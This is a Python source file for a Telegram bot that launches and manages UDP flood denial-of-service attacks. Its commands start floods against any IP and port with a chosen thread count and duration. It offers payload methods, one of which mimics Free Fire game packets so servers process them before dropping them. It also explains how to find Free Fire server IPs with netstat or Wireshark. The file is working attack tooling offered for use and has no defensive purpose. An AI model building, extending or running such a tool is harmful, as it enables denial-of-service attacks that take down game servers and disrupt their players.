"""
Telegram Bot — UDP Flood Controller
Commands:
  /attack <ip> <port> <duration> <threads> — Launch attack
  /stop <id> — Stop specific attack
  /stopall — Stop everything
  /status — Show all active attacks
  /stats <id> — Detailed stats for attack
  /methods — Show available payload methods
  /ffservers — Common Free Fire server info
"""

import asyncio
import uuid
from telegram import Update, BotCommand
from telegram.ext import Application, CommandHandler, ContextTypes
from telegram.constants import ParseMode

from config import BOT_TOKEN, ADMIN_IDS, MAX_THREADS, MAX_DURATION, FF_PORTS
from flood_engine import UDPFloodEngine

engine = UDPFloodEngine()


def is_admin(user_id: int) -> bool:
    return user_id in ADMIN_IDS


# ─── COMMANDS ───

async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        await update.message.reply_text("⛔ Unauthorized.")
        return

    await update.message.reply_text(
        "⚡ **UDP Flood Bot — Free Fire Edition**\n\n"
        "Commands:\n"
        "/attack `<ip>` `<port>` `<duration>` `<threads>` `[method]`\n"
        "/stop `<id>` — Stop attack\n"
        "/stopall — Stop everything\n"
        "/status — Active attacks\n"
        "/stats `<id>` — Attack stats\n"
        "/methods — Payload methods\n"
        "/help — This message",
        parse_mode=ParseMode.MARKDOWN
    )


async def cmd_attack(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        await update.message.reply_text("⛔ Unauthorized.")
        return

    args = context.args
    if len(args) < 4:
        await update.message.reply_text(
            "❌ Usage: `/attack <ip> <port> <duration_sec> <threads> [method]`\n"
            "Example: `/attack 203.0.113.50 10000 60 200 game`",
            parse_mode=ParseMode.MARKDOWN
        )
        return

    try:
        ip = args[0]
        port = int(args[1])
        duration = int(args[2])
        threads = int(args[3])
        method = args[4] if len(args) > 4 else 'game'
    except ValueError:
        await update.message.reply_text("❌ Invalid arguments.")
        return

    if duration > MAX_DURATION:
        await update.message.reply_text(f"❌ Max duration: {MAX_DURATION}s")
        return
    if threads > MAX_THREADS:
        await update.message.reply_text(f"❌ Max threads: {MAX_THREADS}")
        return
    if method not in ['random', 'game', 'dns']:
        await update.message.reply_text("❌ Method must be: random, game, or dns")
        return

    attack_id = str(uuid.uuid4())[:8]

    await update.message.reply_text(
        f"🎯 **ATTACK LAUNCHED**\n\n"
        f"ID: `{attack_id}`\n"
        f"Target: `{ip}:{port}`\n"
        f"Duration: {duration}s\n"
        f"Threads: {threads}\n"
        f"Method: {method}\n"
        f"Status: **FLOODING** 🔥",
        parse_mode=ParseMode.MARKDOWN
    )

    await asyncio.get_event_loop().run_in_executor(
        None,
        engine.start_attack,
        attack_id, ip, port, duration, threads, 1024, method
    )


async def cmd_stop(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return

    if not context.args:
        await update.message.reply_text("Usage: /stop <attack_id>")
        return

    attack_id = context.args[0]
    if engine.stop_attack(attack_id):
        await update.message.reply_text(f"✅ Attack `{attack_id}` stopped.")
    else:
        await update.message.reply_text(f"❌ Attack `{attack_id}` not found.")


async def cmd_stopall(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return

    engine.stop_all()
    await update.message.reply_text("✅ All attacks stopped.")


async def cmd_status(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return

    attacks = engine.list_attacks()
    if not attacks:
        await update.message.reply_text("No active attacks.")
        return

    lines = ["⚡ **ACTIVE ATTACKS**\n"]
    for aid in attacks:
        stats = engine.get_stats(aid)
        if stats:
            lines.append(
                f"🎯 `{aid}` — {stats['pps']:.0f} pps | "
                f"{stats['mbps']:.1f} Mbps | "
                f"{stats['threads_active']} threads | "
                f"{stats['remaining']:.0f}s left"
            )
    await update.message.reply_text('\n'.join(lines), parse_mode=ParseMode.MARKDOWN)


async def cmd_stats(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return

    if not context.args:
        await update.message.reply_text("Usage: /stats <attack_id>")
        return

    attack_id = context.args[0]
    stats = engine.get_stats(attack_id)
    if not stats:
        await update.message.reply_text(f"❌ No data for `{attack_id}`")
        return

    status_emoji = "🔥 FLOODING" if stats['running'] else "⏹ STOPPED"
    await update.message.reply_text(
        f"📊 **Attack Stats — `{attack_id}`**\n\n"
        f"Status: {status_emoji}\n"
        f"Packets sent: `{stats['packets_sent']:,}`\n"
        f"Data sent: `{stats['bytes_sent_mb']:.2f} MB`\n"
        f"Rate: `{stats['pps']:.0f} pps` / `{stats['mbps']:.1f} Mbps`\n"
        f"Threads: {stats['threads_active']}\n"
        f"Errors: {stats['errors']}\n"
        f"Elapsed: {stats['elapsed']}s\n"
        f"Remaining: {stats['remaining']}s",
        parse_mode=ParseMode.MARKDOWN
    )


async def cmd_methods(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return

    await update.message.reply_text(
        "📋 **Payload Methods**\n\n"
        "`random` — Pure random bytes. Maximum throughput.\n"
        "`game` — Mimics Free Fire packet headers. Server processes before dropping.\n"
        "`dns` — DNS query payloads. Causes processing overhead.\n\n"
        "Default: `game` (best for game servers)",
        parse_mode=ParseMode.MARKDOWN
    )


async def cmd_ffservers(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return

    await update.message.reply_text(
        "🎮 **Free Fire Server Info**\n\n"
        f"Common ports: {', '.join(map(str, FF_PORTS))}\n"
        "Protocol: UDP\n\n"
        "**Finding server IPs:**\n"
        "1. Open Free Fire\n"
        "2. Use netstat or Wireshark\n"
        "3. Filter UDP traffic\n"
        "4. Destination IPs = game servers\n\n"
        "```bash\n"
        "# On phone (root/adb):\n"
        "netstat -uap | grep freefire\n"
        "```",
        parse_mode=ParseMode.MARKDOWN
    )


# ─── MAIN ───

def main():
    app = Application.builder().token(BOT_TOKEN).build()

    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("help", cmd_start))
    app.add_handler(CommandHandler("attack", cmd_attack))
    app.add_handler(CommandHandler("stop", cmd_stop))
    app.add_handler(CommandHandler("stopall", cmd_stopall))
    app.add_handler(CommandHandler("status", cmd_status))
    app.add_handler(CommandHandler("stats", cmd_stats))
    app.add_handler(CommandHandler("methods", cmd_methods))
    app.add_handler(CommandHandler("ffservers", cmd_ffservers))

    async def set_commands(application):
        await application.bot.set_my_commands([
            BotCommand("attack", "Launch UDP flood"),
            BotCommand("stop", "Stop attack by ID"),
            BotCommand("stopall", "Stop all attacks"),
            BotCommand("status", "Show active attacks"),
            BotCommand("stats", "Attack statistics"),
            BotCommand("methods", "Payload methods"),
            BotCommand("ffservers", "FF server info"),
        ])

    app.post_init = set_commands

    print("[+] Telegram UDP Flood Bot starting...")
    print("[+] Admin IDs:", ADMIN_IDS)
    app.run_polling(drop_pending_updates=True)


if __name__ == '__main__':
    main()
